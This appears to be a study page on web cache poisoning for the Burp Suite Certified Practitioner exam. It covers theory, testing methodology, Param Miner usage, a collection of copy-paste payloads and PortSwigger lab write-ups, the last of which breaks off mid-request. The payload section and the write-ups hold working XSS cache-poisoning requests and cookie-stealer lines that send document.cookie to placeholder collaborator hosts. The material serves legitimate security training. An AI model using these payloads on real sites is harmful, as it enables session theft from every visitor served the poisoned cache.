---
title: "Web Cache Poisoning"
date: 2026-12-26
draft: false
description: "Theory, testing methodology, bypass techniques and PortSwigger Web Cache Poisoning lab write-ups for BSCP exam preparation."
tags:
  - web-cache-poisoning
  - web
  - bscp
  - labs
categories:
  - methodology
---

## Description

Web cache poisoning is a vulnerability where an attacker manipulates a shared cache (CDN, reverse proxy or load balancer cache) so that it stores a malicious or incorrect response. The poisoned response is then served to other users who request the same cache key. Unlike reflected XSS, where only the attacker's own request is affected, cache poisoning can affect every user who visits the page while the poisoned response is stored in the cache.

The root cause is a difference between the inputs that make up the **cache key** and the inputs that the back-end application uses to generate the response. When the application uses an input that the cache does not include in the key (an **unkeyed input**), we can inject a payload through that input and have the response cached under the normal user URL.

The theory here follows the HTB Academy "Abusing HTTP Misconfigurations" flow: introduction to web cache poisoning, identifying unkeyed parameters, web cache poisoning attacks, advanced cache poisoning techniques, and tools and prevention. The lab write-ups below are the PortSwigger Web Security Academy labs used for BSCP preparation.

## How Web Caching Works

A web cache sits between the user and the back-end server. When a request arrives, the cache checks whether it already has a stored response for that request:

1. If a matching response is stored and still valid, the cache returns it directly without contacting the back-end. This is a **cache hit**.
2. If there is no matching response or it has expired, the cache forwards the request to the back-end, stores the returned response, and sends it to the user. This is a **cache miss**.
3. The stored response is reused for every later request with the same **cache key** until it expires.

Common response headers that tell us the cache is present and how it behaves:

| Header | Meaning |
| :-- | :-- |
| `Cache-Control: max-age=30` | The response can be cached for 30 seconds. |
| `Age: 6` | How many seconds have passed since the cached response was stored. |
| `X-Cache: miss` | The request reached the back-end (or the response was not in cache yet). |
| `X-Cache: hit` | The response was served from the cache. |
| `X-Cache-Key: /js/file.js?callback=...` | Shows the cache key used for the response (supported by some caches/labs). |
| `Vary: User-Agent` | That header is included in the cache key, so different values produce different cache entries. |

### Cache Keys and Unkeyed Inputs

Caches identify equivalent requests using a predefined subset of the request called the **cache key**. Normally this contains the request method, scheme, `Host`, path and maybe the query string. Components that are not part of the key are called **unkeyed**.

If an input is unkeyed and it affects the response, we can use it to poison the cache:

- **Unkeyed headers** - `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Host`, `X-Forwarded-For`, `Origin`, `User-Agent` (when `Vary` does not include it), etc.
- **Unkeyed cookies** - a cookie such as `fehost` that is reflected in the response but not included in the cache key.
- **Unkeyed query string** - the cache ignores the whole query string (or normalizes it away), so a reflected parameter can still poison the shared entry.
- **Unkeyed query parameter** - the cache excludes only a specific parameter such as `utm_content`.
- **Unkeyed body / fat GET** - a GET request with a body whose parameter overrides the query parameter while the cache key is based on the request line only.
- **Parameter cloaking** - the cache and back-end parse `;` differently, so an extra parameter can be hidden behind an unkeyed parameter.
- **URL normalization** - the cache decodes/normalizes the path for the cache key, so an encoded URL can hit a cache entry poisoned with the raw decoded path.
- **Duplicate / ambiguous headers** - for example two `Host` headers where the cache validates one and the back-end uses the other.

## Impact

Cache poisoning can turn an otherwise small input reflection into a widespread attack:

- **Stored XSS / JavaScript injection** - poison a JavaScript file imported by every page (for example `/resources/js/tracking.js` or `/js/geolocate.js`) so every visitor executes our payload.
- **Session hijacking** - execute JavaScript that steals cookies or session tokens and sends them to our server/Collaborator.
- **Open redirect / phishing** - poison cached redirects or inject a malicious script/URL into pages loaded by users.
- **Denial of Service (DoS)** - cache a bad response, an empty body or a redirect for a heavily used URL so all users receive the broken response.
- **Targeted attacks** - when the cache key includes `Vary: User-Agent`, poison only the victim's user-agent entry.
- **Bypass of other protections** - the malicious response comes from the trusted origin, so it may bypass client-side or WAF controls that only inspect the attacker's request.

### Example PoC - XSS through a poisoned script URL

A page imports:

```html
<script src="/resources/js/tracking.js"></script>
```

If the application builds this URL from an unkeyed `X-Forwarded-Host` header:

```http
GET / HTTP/1.1
Host: vulnerable-website.com
X-Forwarded-Host: attacker.example
```

the response contains:

```html
<script src="//attacker.example/resources/js/tracking.js"></script>
```

The attacker hosts `/resources/js/tracking.js` with the payload:

```javascript
alert(document.cookie)
```

After the response is cached, every user visiting the home page receives the attacker's script URL and executes the payload.

### Example PoC - DoS through cache poisoning

Because the cache stores one response for every user, poisoning any widely used resource can break the site for everyone until the cache expires. For example, if the back-end redirects based on an unkeyed `X-Forwarded-Host` or `X-Forwarded-Scheme` value, an attacker can poison the cached response for `/` or a JavaScript file to a non-existent host:

```http
GET /?cb=random123 HTTP/1.1
Host: vulnerable-website.com
X-Forwarded-Scheme: http
X-Forwarded-Host: nonexistent.invalid
```

When the cache buster is removed and the response is cached, every visitor is redirected to `https://nonexistent.invalid/...` or loads a broken asset, so the page fails to load for all users. A cached empty or error response for a critical resource works the same way.

### Prevention Basics

- Include every input that affects the response in the cache key (for example add the relevant headers to `Vary`, or normalize and validate them).
- Do not let unkeyed headers such as `X-Forwarded-Host` or `X-Forwarded-Scheme` control URLs, redirects or script sources. Restrict forwarded headers to trusted proxies.
- Strip or reject unexpected query parameters, duplicate parameters and `;` separators consistently at the cache and back-end.
- Disable caching for responses that depend on user-specific input, and keep cache TTLs reasonable.

## Testing Methodology (BSCP)

Web cache poisoning testing follows these steps:

1. **Find a cache oracle** - a page/resource that returns cache headers (`Cache-Control`, `Age`, `X-Cache`) and reflects some input. The home page is usually the best starting point; static JS files like `/resources/js/tracking.js` and `/js/geolocate.js` are also common targets.
2. **Confirm caching** - send the same request twice and watch `X-Cache`. Normally the first request is `miss` and the second is `hit`. Also note the TTL (`max-age`), because a cached response can hide the real back-end response until it expires.
3. **Add a cache buster** - use a unique parameter/header that is part of the cache key so your tests do not poison real users. See the next section.
4. **Find unkeyed inputs** - manually add random values to headers, cookies, query parameters and body parameters and observe whether the response changes. Use Param Miner to discover hidden headers/parameters/cookies automatically.
5. **Understand the context** - check where the unkeyed value is reflected: HTML body, HTML attribute, script URL, JavaScript string/object, CSS, redirect `Location`, etc. This decides the payload needed.
6. **Get the response cached** - send the malicious request with the cache buster removed. The cache stores the response under the legitimate key (for example the normal URL with no buster).
7. **Verify and deliver** - load the URL in a browser/repeater, confirm `X-Cache: hit` and the payload executes. Keep re-poisoning the cache if the TTL is short, and wait for the victim to visit.

## Cache Buster Technique (Beginner Friendly)

A **cache buster** is a unique value added to a request so that the request creates its own cache entry instead of overwriting the entry used by normal users. It is important during testing because otherwise your very first test request could poison the real page before you understand the behaviour.

A cache buster must be part of the **cache key**. What works depends on the target:

| Situation | Cache buster examples |
| :-- | :-- |
| Query string is part of the cache key | Append a random parameter: `?cb=asdf1234` |
| Query string is unkeyed (Lab 5) | Use a keyed header such as `Origin: https://cachebuster.example.com` or `Accept-Encoding: gzip, deflate, cachebuster` |
| Param Miner | Enable "Add static/dynamic cache buster" and "Include cache busters in headers" so Burp adds one automatically |

### How to verify a cache buster

Do not assume an input is a cache buster just because it is different. Test it:

1. Send the request with a fresh random value -> it should be `X-Cache: miss` (new cache key created).
2. Send the exact same request again -> it should be `X-Cache: hit`.
3. Change the cache-buster value a little -> it should be `X-Cache: miss` again.
4. Send that changed request again -> it should be `X-Cache: hit`.

If the first request already returns `hit`, or changing the value does not return `miss`, then that input is not part of the cache key (it is unkeyed) and it is not a usable cache buster. Also remember that a cache-buster value you already used has its own stored response, so always use a new random value for a new test.

When the final exploit is ready, **remove the cache buster** so that the malicious response is stored under the exact URL/key that the victim will request.

## Common Web Cache Poisoning Techniques

| Technique | How it works | Example lab |
| :-- | :-- | :-- |
| Unkeyed header | A header affects the response but is not in the cache key | Lab 1 (`X-Forwarded-Host`), Lab 3 (`X-Forwarded-Scheme` + `X-Forwarded-Host`) |
| Unkeyed cookie | A cookie is reflected in the response but cookies are not keyed | Lab 2 (`fehost`) |
| Targeted via `Vary` | `Vary: User-Agent` makes each user-agent a separate cache entry; poison only the victim's UA | Lab 4 (`X-Host` + victim User-Agent) |
| Unkeyed query string | Entire query string is excluded from the cache key | Lab 5 (`Origin` as cache buster, reflection in canonical link) |
| Unkeyed query parameter | Only a specific parameter (for example `utm_content`) is excluded from the key | Lab 6 |
| Parameter cloaking | Cache and back-end disagree on `;` delimiter, hiding a duplicate parameter behind an unkeyed one | Lab 7 (`utm_content=foo;callback=alert(1)`) |
| Fat GET | Back-end parses parameters from a GET body, cache ignores the body | Lab 8 (`callback=alert(1)` in body) |
| URL normalization | Cache decodes/normalizes the path for its key, so encoded browser URL hits raw poisoned path | Lab 9 |
| Duplicate / ambiguous headers | Two `Host` headers: cache/front-end uses one, back-end uses another | Ambiguous requests lab |
| Cache key injection | Delimiter confusion in the cache key string lets two different requests share a key | Advanced cache key injection |

## Tips & Tricks to Identify Web Cache Poisoning

- Look for `Cache-Control`, `Age`, `X-Cache`, `X-Cache-Key`, `CF-Cache-Status`, `Vary` and similar headers. If `X-Cache` exists, the target is using a cache.
- Check `/resources/js/tracking.js` and `/js/geolocate.js` in the page source. These JS files are loaded by pages and are common poison targets; look at the response to see whether they are cached and whether their URL/path is generated dynamically.
- If you see `/resources/js/tracking.js` but no `X-Cache` header, do not assume cache poisoning - the response may not be cached.
- Use `Pragma: x-get-cache-key` (or `Pragma: akamai-x-get-cache-key` for Akamai) to try to display the cache key in the response.
- Check for reflections in places like `<link rel="canonical">`, Open Graph `<meta>` tags, `<script src=...>`, inline JavaScript objects (`data = {"frontend":"..."}`) and error messages.
- Always test with a cache buster first; do not poison the live cache while learning the behaviour.
- Send the poisoning request **multiple times**. In real labs/caches you may need to send it 5-10+ times until `X-Cache: hit` and your payload is reflected; when the cache TTL expires, the good response comes back and you have to re-poison.
- Pay attention to TTL. `max-age` can be 10, 30 or 35 seconds; if the victim has not visited before expiry, re-poison.
- When `Vary: User-Agent` is present, your own browser/Repeater User-Agent only poisons your own entry. Leak the victim's User-Agent with an XSS/image callback and then use that exact value.
- Test all input locations: headers, cookies, query string, specific query params, path, body (fat GET), and separators such as `;`, `&`, duplicate parameters.
- Use Burp Comparer or response diffing to spot subtle changes (status code, redirect Location, canonical link, script source) after adding an input.
- Use a fake/OAST domain (Burp Collaborator or exploit server) during proof of concept so you do not affect real users; once confirmed, switch to the real payload and remove the cache buster.

## Tools & Extensions Usage

### Param Miner

Install from the BApp Store: **Extensions -> BApp Store -> Param Miner**.

- **Guess headers**: right-click a request -> `Extensions -> Param Miner -> Guess headers`. It sends requests with many header names/values and reports inputs that change the response.
- **Guess cookies**: right-click -> `Extensions -> Param Miner -> Guess cookies`.
- **Guess GET parameters**: right-click -> `Extensions -> Param Miner -> Guess GET parameters`.
- **Parameter cloaking scan**: right-click -> `Extensions -> Param Miner -> Bulk scan -> Rails parameter cloaking scan`. This finds parameters hidden after an unkeyed parameter with `;` (Lab 7).
- **View results**: Burp Pro shows findings in the **Issues** pane; Burp Community shows them in `Extensions -> Installed -> Param Miner -> Output`.
- Param Miner options allow automatic **cache busters** (`Add static/dynamic cache buster`, `Include cache busters in headers`) so every request it sends has a unique key and does not poison real users.

### Burp Suite tools

- **Proxy HTTP history** - find the original requests, cookies set by the server and cached resources.
- **Repeater** - modify headers/body/path, replay until `X-Cache: hit`, and use `Open response in browser` to verify XSS.
- **Comparer** - compare a baseline response with the response after adding an input to see what changed.
- **Intruder** - send repeated poisoning requests (for short TTL or victim timing) and fuzz values.
- **Collaborator / Exploit server** - detect blind/OOB effects and host `/resources/js/tracking.js` or redirect payloads.
- For fat GET requests, add the body after a blank line and make sure `Content-Length` matches; Burp's "Update Content-Length" option can help, but in HTTP/2 the body is sent as DATA frames.

## BSCP Exam Ready Payloads

Copy-paste payloads extracted from the BSCP study sources ([DingyShark](https://github.com/DingyShark/BurpSuiteCertifiedPractitioner), [botesjuan](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study#web-cache-poison), [py-us3r roadmap](https://py-us3r.github.io/bscp-roadmap-bscproadmap/)) and the PortSwigger labs. Replace placeholders such as `EXPLOIT.net`, `OASTIFY.COM`, `TARGET.net` and `TARGET` with your exploit server / Burp Collaborator / lab domain.

### Unkeyed header payloads

Headers to try first on `/` and on `/resources/js/tracking.js`:

```http
X-Forwarded-Host: EXPLOIT.net
X-Host: EXPLOIT.net
X-Forwarded-Server: EXPLOIT.net
X-Forwarded-For: EXPLOIT.net
```

DingyShark - unkeyed header with XSS reflection:

```http
X-Forwarded-Host: kek.com"></script><script>alert(document.cookie)</script>//
```

XSS reflection in the page/script source:

```http
GET /?cb=123 HTTP/1.1
Host: vulnerable.net
X-Forwarded-Host: exploit-server.net"></script><script>alert(document.cookie)</script>//
```

### Targeted `Vary: User-Agent` payload

DingyShark - you must use the victim's exact User-Agent leaked from the comment section:

```http
GET / HTTP/1.1
Host: vulnerable.net
User-Agent: THE SPECIAL USER-AGENT OF THE VICTIM
X-Host: attacker.com
```

Leak the victim User-Agent with an image/comment:

```html
<img src="http://COLLABORATOR.net">
```

### Unkeyed cookie payloads

DingyShark - `fehost` cookie breakout:

```http
Cookie: session=x; fehost=prod-cache-01"}</script><script>alert(1)</script>//
```

```http
Cookie: fehost=jackmason"-alert(1)-"jack
```

```http
Cookie: fehost=sadf"-alert(1)-"asf
```

### Multiple headers payloads (`X-Forwarded-Scheme` + `X-Forwarded-Host`)

botesjuan - test with a cache buster `cb=123` first, then remove it:

```http
GET /resources/js/tracking.js?cb=123 HTTP/2
Host: TARGET.net
X-Forwarded-Host: EXPLOIT.net
X-Forwarded-Scheme: nothttps
```

DingyShark version:

```http
GET /resources/js/tracking.js HTTP/1.1
Host: TARGET.net
X-Forwarded-Host: exploit-server.web-security-academy.net
X-Forwarded-Scheme: http
```

### Ambiguous / duplicate `Host` header payloads

botesjuan - cache validates one Host while the back-end uses the other:

```http
Host: TARGET.net
Host: EXPLOIT.net
```

Full request with tracking script:

```http
GET /resources/js/tracking.js HTTP/1.1
Host: TARGET.net
Host: exploit-server.net
```

### Unkeyed query string / unkeyed parameter payloads

DingyShark - unkeyed query string with `Origin: x` as cache buster:

```http
GET /?search=kek'/><script>alert(1)</script>
Origin: x
```

```http
GET /?utm_content=123'/><script>alert(1)</script>
```

PortSwigger / botesjuan - unkeyed `utm_content` with cookie stealer:

```http
GET /?utm_content='/><script>document.location="https://OASTIFY.COM?c="+document.cookie</script>
```

```http
GET /?utm_content='/><script>alert(1)</script>
```

Canonical-link reflection style:

```http
GET /?cb=asdfasfasfasf'/><script>alert(1)</script>
Origin: https://cachebuster-werwerwer.example.com
```

### Parameter cloaking payloads

botesjuan - test the hidden duplicate `callback` first:

```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=fuzzer;callback=EVILFunction
```

Working alert payload:

```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=fuzzer;callback=alert(1)
```

Cookie stealer with `utm_content` cloaking (URL-encoded `+` and `;`):

```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=fuzzer;callback=document.location='https://OASTIFY.COM?nuts='%2bdocument.cookie%3b HTTP/2
```

URL-decoded version:

```http
GET /js/geolocate.js?callback=setCountryCookie&utm_content=fuzzer;callback=document.location='https://OASTIFY.COM?nuts='+document.cookie; HTTP/2
```

### Fat GET / duplicate parameter payloads

DingyShark - duplicate parameter in the URL first:

```http
GET /js/geolocate.js?callback=setCountryCookie&callback=FUZZERFunction; HTTP/2
```

Fat GET with body overriding the query parameter:

```http
GET /js/geolocate.js?callback=setCountryCookie HTTP/2
Host: TARGET.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 17

callback=alert(1)
```

Harmless test first (26 bytes):

```http
GET /js/geolocate.js?callback=setCountryCookie&cb=probe001 HTTP/2
Host: TARGET.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 26

callback=arbitraryFunction
```

### URL normalization payloads

DingyShark version:

```text
/random"><script>alert(1)</script>
```

Lab payload with raw path and percent-encoded victim URL:

```text
/random</p><script>alert(1)</script><p>foo
```

Deliver the encoded version to the victim after caching the raw path:

```text
/random%3C/p%3E%3Cscript%3Ealert(1)%3C/script%3E%3Cp%3Efoo
```

### Exploit server `/resources/js/tracking.js` payloads

Simple check:

```javascript
alert(document.cookie)
```

DingyShark cookie stealer:

```javascript
document.write('<img src="http://burp.oastify.com?c='+document.cookie+'" />')
```

botesjuan cookie stealer for the tracking path:

```javascript
document.location='https://OASTIFY.COM/?cookies='+document.cookie;
```

Ambiguous Host / multiple headers variants:

```javascript
document.location='https://OASTIFY.COM/?CacheCookies='+document.cookie;
```

```javascript
document.location='https://OASTIFY.COM/?poisoncache='+document.cookie;
```

### Exam-stage quick payloads

py-us3r - Stage 1 web cache poisoning with tracking.js:

```http
GET /
Host: <exploit-server>.web-security-academy.net
X-Forwarded-For: <exploit-server>.web-security-academy.net
X-Forwarded-Host: <exploit-server>.web-security-academy.net
```

Exploit server file `/resources/js/tracking.js`:

```javascript
location='https://<BURP-COLLABORATOR>?cookie='+document.cookie
```

Multiple-header test with cache buster:

```http
GET /resources/js/tracking.js?cb=123 HTTP/2
Host: TARGET.net
X-Forwarded-Host: EXPLOIT.net
X-Forwarded-Scheme: nothttps
```

After the poison request returns `X-Cache: hit` or the redirect points to your exploit server, remove `?cb=123`, resend the request multiple times (often 5-10+ times) and wait for the victim to trigger the cached response.

## References

- [PortSwigger - Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [PortSwigger - Exploiting cache design flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws)
- [PortSwigger - Exploiting cache implementation flaws](https://portswigger.net/web-security/web-cache-poisoning/exploiting-implementation-flaws)
- [PortSwigger Research - Practical Web Cache Poisoning](https://portswigger.net/research/practical-web-cache-poisoning)
- [PortSwigger Research - Web Cache Entanglement](https://portswigger.net/research/web-cache-entanglement)
- [HTB Academy - Abusing HTTP Misconfigurations](https://academy.hackthebox.com/course/preview/abusing-http-misconfigurations)
- [OWASP WSTG - Testing for Web Cache Poisoning](https://wstg.owasp.org/latest/06-Configuration_and_Deployment_Management/14-Web_Cache_Poisoning/)
- [DingyShark/BurpSuiteCertifiedPractitioner](https://github.com/DingyShark/BurpSuiteCertifiedPractitioner)
- [botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study#web-cache-poison)
- [py-us3r - BSCP Roadmap](https://py-us3r.github.io/bscp-roadmap-bscproadmap/)

## PortSwigger Labs 

### Lab: Web cache poisoning with an unkeyed header

Goal : To solve this lab, poison the cache with a response that executes alert(document.cookie) in the visitor's browser. 

Analysis : 

For analysis, we send the `/` request to Repeater and the response shows the following headers:

```text
Cache-Control: max-age=30
Age: 0
X-Cache: miss
```

`Cache-Control` and `X-Cache` indicate that we can test this page for web cache poisoning.

If we send the request twice, the first request returns `X-Cache: miss` and the second request returns `X-Cache: hit`.

So we will use the cache buster technique to identify and test this.

Exploitation :

Use the Param Miner extension to identify which header we can poison.

Right-click > Extensions > Param Miner > Guess headers

Param Miner shows that `x-forwarded-host~%s.%h` can be injected.

```request
GET /?cdf=123 HTTP/2
Host: 0a1d00c3034706738066a31d00f10034.web-security-academy.net
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i

```

```response
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
X-Frame-Options: SAMEORIGIN
Cache-Control: max-age=30
Age: 2
X-Cache: hit
Content-Length: 11013
```

When we add the random parameter `/?cdf=123` and send it again, it hits `X-Cache: hit`.

```request
GET /?cdf=123 HTTP/2
Host: 0a1d00c3034706738066a31d00f10034.web-security-academy.net
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
X-Forwarded-Host: exploit-0aa100160307060b801ea2b7012e00ec.exploit-server.net
```

When we send this, we can see the exploit server URL reflected in the response:

```response
       <script type="text/javascript" src="//exploit-0aa100160307060b801ea2b7012e00ec.exploit-server.net/resources/js/tracking.js">
```

So we will put that reflected path in the exploit server.

File: `/resources/js/tracking.js`

Body: `alert(document.cookie)`

After that, store the exploit and send the request again.

`https://LAB-ID.web-security-academy.net/?cdf=123`

Open the lab URL with the cache buster parameter you used, and if the alert pops up, it confirms the exploit will work.

For exploitation, just delete the cache buster parameter you added, send that request, then open the lab URL and the alert pops up, so the lab is solved.

### Lab: Web cache poisoning with an unkeyed cookie

Goal :  To solve this lab, poison the cache with a response that executes alert(1) in the visitor's browser. 

Analysis : 

Based on the analysis, we found it is the same as the above lab, so we will use the cache buster technique: send it twice and it still hits the same.

We can use Param Miner for finding injection points.

Right-click > Extensions > Param Miner > Guess cookies

We can also view the result under:

Extensions > Param Miner > Output

```text
Identified parameter on 0ac500ae042f79ce80bb493f00cd0087.web-security-academy.net: fehost
Identified parameter on 0ac500ae042f79ce80bb493f00cd0087.web-security-academy.net: fehost
```  
We can also view it under Issues like Lab 1.

We can see the extension says `fehost` has severe cache poisoning, so we will add that value in the cookie and see what happens: `Cookie: fehost=anything`.

```request
GET /?cache=123 HTTP/2
Host: 0ac500ae042f79ce80bb493f00cd0087.web-security-academy.net
Cookie: fehost=anything
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

```response 
<script>
            data = {"host":"0ac500ae042f79ce80bb493f00cd0087.web-security-academy.net","path":"/","frontend":"anything"}
```

We can see it is reflected in the response.

Exploitation :

When we send `Cookie: fehost=` with no value, we can see `""` exists in the response, so we need to bypass it.

```javascript
       <script>
            data = {"host":"0ac500ae042f79ce80bb493f00cd0087.web-security-academy.net","path":"/","frontend":""}
        </
```

For testing how to bypass it, open the developer console:

right-click > Inspect > Console

Put this payload in the console: `data = {"frontend": ""-alert()-""}`

**How this bypass works:** the first `"` closes the double-quoted string, `-alert()` executes `alert()` and subtracts its return value, and the last `"` starts a new string. JavaScript evaluates the expression even though the original JSON was only a string value. That is why `sadf"-alert(1)-"asf` breaks out of the double-quoted JavaScript object and executes `alert(1)`.

We can see a pop-up appears.

Send `Cookie: fehost=sadf"-alert(1)-"asf` and hit Send.

Then visit the URL with the cache buster parameter we used:

`https://LAB-ID.web-security-academy.net/?cache=123`

The alert pops up. So we will delete the cache buster parameter and send the request without it.

```request
GET / HTTP/2
Host: 0ac500ae042f79ce80bb493f00cd0087.web-security-academy.net
Cookie: fehost=sadf"-alert(1)-"asf
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i

```

The Lab is solved. 

### Lab: Web cache poisoning with multiple headers 

Goal : To solve this lab, poison the cache with a response that executes alert(document.cookie) in the visitor's browser. 

Analysis :

Same as the above labs, we can see `Cache-Control` and `X-Cache`.

So we will use the cache buster technique to confirm the exploit.

We can use Param Miner for finding injection points.

Right-click > Extensions > Param Miner > Guess headers

Param Miner found `X-Forwarded-Scheme`.

**How `X-Forwarded-Scheme` works:** the back-end application uses this header (set by the reverse proxy) to know whether the original request came over HTTP or HTTPS. When the value is anything other than `https` (for example `http`, `nonhttp`), the application believes the request is insecure and responds with a 302 redirect to the `https://` version of the same URL. The redirect `Location` is built from the host. Because `X-Forwarded-Host` is also unkeyed, adding both headers makes the redirect point to `https://<X-Forwarded-Host>/...`. That is why we need both headers: `X-Forwarded-Scheme` triggers the redirect and `X-Forwarded-Host` controls where it redirects. In this lab the page requests `/resources/js/tracking.js`; poisoning that path with a redirect to our exploit server makes the page load our malicious tracking script.

When we change the value of `X-Forwarded-Scheme` from `http`/`https` to `nonhttp`, we can see a 302 redirect is returned.

***Note: When sending the request, notice we have to change the cache buster parameter value again and again because the web cache already stores a response for each cache buster value we have sent.***

After that, we will try to use Param Miner again on that request to search for another header.

We can also view the result under:

Extensions > Param Miner > Output

We can see the `X-Forwarded-Host` header puts the value into the redirect.

Set `X-Forwarded-Host: example.com` and change the URL to a new cache buster parameter.

We can see it is a redirect.

***Note: Why didn't Param Miner find the two headers simultaneously? Because if you delete `X-Forwarded-Scheme` and send only the `X-Forwarded-Host` header, nothing changes. That's why we need both headers, and the other header can only be found when `X-Forwarded-Scheme` is present.***

Exploitation :

Take the request `/resources/js/tracking.js`.

In the exploit server, like in Lab 1, change the Body and File values.

Body: `alert(document.cookie)`

File: `/resources/js/tracking.js`

Put the exploit server URL into `X-Forwarded-Host`.

```text
GET /resources/js/tracking.js?cdb=123 HTTP/2
Host: 0a85004a0480a0ea8174160200a30037.web-security-academy.net
X-Forwarded-Scheme: nothttp
X-Forwarded-Host: exploit-0af100340426a0aa81fa15e20185004b.exploit-server.net
Cookie: session=hM979Osxdki7qz2Fhh2bld2WlnRMpskl
Sec-Ch-Ua-Platform: "Linux"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: script
Referer: https://0a85004a0480a0ea8174160200a30037.web-security-academy.net/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1 
```

With the cache buster parameter, we can confirm the exploit when it returns the 302 redirect or the alert in the response.

After confirming, delete the cache buster parameter and send the request until it hits the cache, then wait for the victim visit.

```request
GET /resources/js/tracking.js HTTP/2
Host: 0a85004a0480a0ea8174160200a30037.web-security-academy.net
X-Forwarded-Scheme: nothttp
X-Forwarded-Host: exploit-0af100340426a0aa81fa15e20185004b.exploit-server.net
Cookie: session=hM979Osxdki7qz2Fhh2bld2WlnRMpskl
Sec-Ch-Ua-Platform: "Linux"
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: script
Referer: https://0a85004a0480a0ea8174160200a30037.web-security-academy.net/
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=1 
```

To simulate the victim, reload the home page in the browser and make sure that the `alert()` fires and the lab is solved.

### Lab: Targeted web cache poisoning using an unknown header

Goal : To solve this lab, you need to poison the cache with a response that executes alert(document.cookie) in the visitor's browser. However, you also need to make sure that the response is served to the specific subset of users to which the intended victim belongs.

Analysis : 

As per analysis, we found this is the same as the above labs with `X-Cache`, `Cache-Control`, and a new header exists: `Vary: User-Agent` (`Vary : value` header).

We will use a cache buster in `User-Agent`: `cache-buster-asfasfasf`.

We will use Param Miner like in the previous labs.

We found the `X-Host` header from Param Miner.

When we put the `X-Host: example.com` header and send the request, we can see a cache hit and it overwrites the original `Host` value.

```request
GET / HTTP/1.1
Host: 0ae100b6038ad91b82292f91003800ef.h1-web-security-academy.net
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
X-Host: example.com
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36 cache-buster-asfasfasf
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
